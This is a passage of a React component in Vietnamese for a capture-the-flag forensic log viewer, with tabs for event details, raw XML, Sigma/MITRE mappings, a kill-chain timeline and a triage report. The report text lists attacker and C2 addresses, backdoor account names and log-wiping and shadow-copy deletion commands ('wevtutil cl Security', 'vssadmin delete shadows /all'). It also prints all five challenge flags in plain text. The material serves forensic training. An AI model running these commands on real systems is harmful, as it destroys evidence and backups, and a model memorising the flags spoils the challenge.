                <button
                  onClick={() => setInspectorTab("xml")}
                  className={`flex-1 py-1 rounded transition-colors ${
                    inspectorTab === "xml" ? "bg-slate-800 text-white font-medium" : "text-slate-400"
                  }`}
                >
                  Mã XML Gốc
                </button>
                <button
                  onClick={() => setInspectorTab("sigma")}
                  className={`flex-1 py-1 rounded transition-colors ${
                    inspectorTab === "sigma" ? "bg-slate-800 text-white font-medium" : "text-slate-400"
                  }`}
                >
                  Sigma & MITRE
                </button>
              </div>

              {/* Content 1: Details */}
              {inspectorTab === "details" && (
                <div className="space-y-2 text-xs">
                  <div className="p-2.5 rounded bg-slate-900 border border-slate-800">
                    <span className="text-slate-400 block text-[11px] mb-1 font-semibold">Tóm tắt sự cố:</span>
                    <p className="text-white font-medium leading-relaxed">{activeLog.summary}</p>
                    <div className="mt-2 text-[11px] text-slate-400 flex items-center gap-2">
                      <span className="font-bold text-slate-300">Máy trạm:</span>
                      <span className="font-mono">{activeLog.computer}</span>
                    </div>
                  </div>

                  <div className="p-2.5 rounded bg-slate-900 border border-slate-800 max-h-48 overflow-y-auto">
                    <span className="text-slate-400 block text-[11px] mb-1.5 font-semibold">
                      Dữ liệu bóc tách (EventData Attributes):
                    </span>
                    <div className="space-y-1 font-mono text-[11px]">
                      {Object.entries(activeLog.details).map(([k, v]) => (
                        <div key={k} className="flex flex-col sm:flex-row sm:gap-1.5 pb-1 border-b border-slate-800/50">
                          <span className="text-blue-400 font-semibold">{k}:</span>
                          <span className="text-slate-200 break-all">{v}</span>
                        </div>
                      ))}
                    </div>
                  </div>
                </div>
              )}

              {/* Content 2: Raw XML */}
              {inspectorTab === "xml" && (
                <div className="relative">
                  <pre className="p-2.5 rounded bg-slate-900 border border-slate-800 text-[10px] font-mono text-cyan-300 overflow-x-auto max-h-60 whitespace-pre-wrap">
                    {activeLog.rawXml}
                  </pre>
                  <button
                    onClick={() => handleCopy(activeLog.rawXml, "mã XML")}
                    className="absolute top-2 right-2 p-1 bg-slate-800 hover:bg-slate-700 rounded text-slate-300"
                    title="Chép XML"
                  >
                    <Copy className="w-3 h-3" />
                  </button>
                </div>
              )}

              {/* Content 3: Sigma & MITRE */}
              {inspectorTab === "sigma" && (
                <div className="space-y-2 text-xs">
                  <div className="p-2.5 rounded bg-purple-950/40 border border-purple-500/30 text-purple-300">
                    <span className="text-[11px] font-bold text-purple-400 block mb-1">
                      MITRE ATT&CK Tactic & Technique:
                    </span>
                    <div className="font-mono text-sm font-bold text-white mb-0.5">{activeLog.mitreId}</div>
                    <div className="text-purple-200 text-xs">Chiến thuật: {activeLog.mitreTactic}</div>
                  </div>

                  {activeLog.sigmaRule ? (
                    <div className="p-2.5 rounded bg-amber-950/40 border border-amber-500/30 text-amber-200">
                      <span className="text-[11px] font-bold text-amber-400 block mb-1 flex items-center gap-1">
                        <AlertTriangle className="w-3.5 h-3.5" /> Quy Tắc Phát Hiện Sigma Khớp:
                      </span>
                      <div className="font-mono text-[11px]">{activeLog.sigmaRule}</div>
                    </div>
                  ) : (
                    <div className="p-2.5 rounded bg-slate-900 border border-slate-800 text-slate-400 text-[11px]">
                      Sự kiện này thuộc mức kiểm toán bình thường hoặc chưa kích hoạt luật Sigma đặc biệt.
                    </div>
                  )}
                </div>
              )}
            </div>

            {/* Flag Evidence Box if flag bearer */}
            {activeLog.isFlagBearer && activeLog.flagValue && (
              <div className="p-3 rounded-lg bg-emerald-950/60 border border-emerald-500/40 text-emerald-300 text-xs space-y-1.5">
                <div className="flex items-center justify-between font-semibold text-emerald-400">
                  <span className="flex items-center gap-1.5">
                    <CheckCircle2 className="w-3.5 h-3.5" />
                    Chứng cứ chứa Cờ (CTF Flag Evidence):
                  </span>
                  <button
                    onClick={() => handleCopy(activeLog.flagValue!, "Flag")}
                    className="px-2 py-0.5 rounded bg-emerald-600 hover:bg-emerald-500 text-white text-[10px] font-sans transition-colors"
                  >
                    Sao Chép Cờ
                  </button>
                </div>
                <code className="block font-mono text-[11px] bg-slate-950 p-1.5 rounded border border-emerald-500/30 text-emerald-200 select-all break-all">
                  {activeLog.flagValue}
                </code>
              </div>
            )}
          </div>
        </div>
      )}

      {/* Main Mode 2: Chronological Attack Timeline */}
      {viewMode === "timeline" && (
        <div className="bg-slate-950 rounded-lg border border-slate-800 p-4 space-y-3">
          <div className="flex items-center justify-between pb-2 border-b border-slate-800">
            <span className="font-semibold text-white text-xs flex items-center gap-2">
              <Clock className="w-4 h-4 text-cyan-400" />
              Trình Tự Tấn Công Theo Dòng Thời Gian (Kill-Chain Progression)
            </span>
            <span className="text-[11px] text-slate-400">{mockIncidentLogs.length} mắt xích sự kiện</span>
          </div>

          <div className="relative pl-6 space-y-4 before:absolute before:left-2.5 before:top-2 before:bottom-2 before:w-0.5 before:bg-slate-800">
            {mockIncidentLogs.map((log, index) => (
              <div key={log.id} className="relative group">
                <div
                  className={`absolute -left-[19px] top-1 w-3.5 h-3.5 rounded-full border-2 bg-slate-950 ${
                    log.level === "Critical"
                      ? "border-rose-500"
                      : log.level === "High"
                      ? "border-amber-500"
                      : "border-blue-500"
                  }`}
                />
                <div className="bg-slate-900/90 border border-slate-800 hover:border-slate-700 p-3 rounded-lg text-xs space-y-1.5 transition-all">
                  <div className="flex items-center justify-between">
                    <span className="font-mono text-slate-400 text-[11px]">{log.timestamp}</span>
                    <span className="text-[10px] px-2 py-0.5 rounded font-mono font-bold bg-purple-950 text-purple-300 border border-purple-500/20">
                      {log.mitreTactic} ({log.mitreId})
                    </span>
                  </div>
                  <div className="font-semibold text-white text-sm">{log.summary}</div>
                  <div className="text-[11px] text-slate-400 font-mono">
                    Thực thi bởi: <span className="text-emerald-400">{log.user}</span> trên{" "}
                    <span className="text-slate-300">{log.computer}</span>
                  </div>
                  {log.isFlagBearer && (
                    <div className="pt-1 flex items-center justify-between text-[11px] text-emerald-400">
                      <span>Phát hiện Cờ: {log.flagValue}</span>
                      <button
                        onClick={() => handleCopy(log.flagValue!, "Flag")}
                        className="text-[10px] px-2 py-0.5 bg-emerald-600/30 text-emerald-300 border border-emerald-500/30 rounded hover:bg-emerald-600 hover:text-white"
                      >
                        Chép Flag
                      </button>
                    </div>
                  )}
                </div>
              </div>
            ))}
          </div>
        </div>
      )}

      {/* Main Mode 3: Executive Incident Report */}
      {viewMode === "report" && (
        <div className="bg-slate-950 rounded-lg border border-slate-800 p-4 space-y-4 text-xs">
          <div className="flex items-center justify-between pb-3 border-b border-slate-800">
            <div>
              <h4 className="font-bold text-white text-sm">Báo Cáo Tóm Tắt Hiện Trường Sự Cố (Forensic Triage Report)</h4>
              <p className="text-[11px] text-slate-400">Tự động tổng hợp chỉ số xâm nhập IOCs, tài khoản bị chiếm đoạt và quy tắc phòng thủ</p>
            </div>
            <button
              onClick={() => {
                const reportContent = `BÁO CÁO PHÂN TÍCH HIỆN TRƯỜNG SỰ CỐ CYBERARENA 2026
Mục tiêu: DC-SRV01.CORP.LOCAL & FINANCE-PC.CORP.LOCAL
IP Kẻ tấn công: 185.220.101.55 (RDP Brute Force)
C2 Server: 194.26.29.112:4444
Tài khoản bị xâm phạm: johndoe -> Administrator_Backdoor
Mã độc sử dụng: updater.exe, backdoor.exe, Mimikatz, vssadmin delete shadows
Cờ giải mã:
1. CyberArena{lets_hack_the_planet_2026}
2. CyberArena{Log_Recovery_EventID_1102_Administrator_Backdoor}
3. CyberArena{Persistence_SchTasks_Registry_RunKey_Master}
4. CyberArena{EventLog_Sysmon_Process_Creation_4688}
5. CyberArena{Telegram_Stealer_C2_Bot_Token_Exposed}`;
                handleCopy(reportContent, "báo cáo tóm tắt");
              }}
              className="px-3 py-1.5 rounded-lg bg-blue-600 hover:bg-blue-500 text-white font-medium flex items-center gap-1.5 transition-colors"
            >
              <Copy className="w-3.5 h-3.5" />
              Sao Chép Toàn Bộ Báo Cáo
            </button>
          </div>

          <div className="grid grid-cols-1 md:grid-cols-3 gap-3 font-mono">
            <div className="p-3 rounded bg-slate-900 border border-slate-800 space-y-1">
              <span className="text-slate-400 text-[10px] uppercase font-bold">Địa Chỉ IP Độc Hại (IOC)</span>
              <div className="text-amber-400 font-bold">185.220.101.55</div>
              <div className="text-amber-400 font-bold">194.26.29.112:4444</div>
            </div>
            <div className="p-3 rounded bg-slate-900 border border-slate-800 space-y-1">
              <span className="text-slate-400 text-[10px] uppercase font-bold">Tài Khoản Backdoor & Leo Quyền</span>
              <div className="text-rose-400 font-bold">Administrator_Backdoor</div>
              <div className="text-rose-400 font-bold">support_admin_temp</div>
            </div>
            <div className="p-3 rounded bg-slate-900 border border-slate-800 space-y-1">
              <span className="text-slate-400 text-[10px] uppercase font-bold">Kỹ Thuật Xóa Dấu Vết</span>
              <div className="text-purple-400 font-bold">wevtutil cl Security (Event 1102)</div>
              <div className="text-purple-400 font-bold">vssadmin delete shadows /all</div>
            </div>
          </div>
        </div>
      )}
    </div>
  );
};
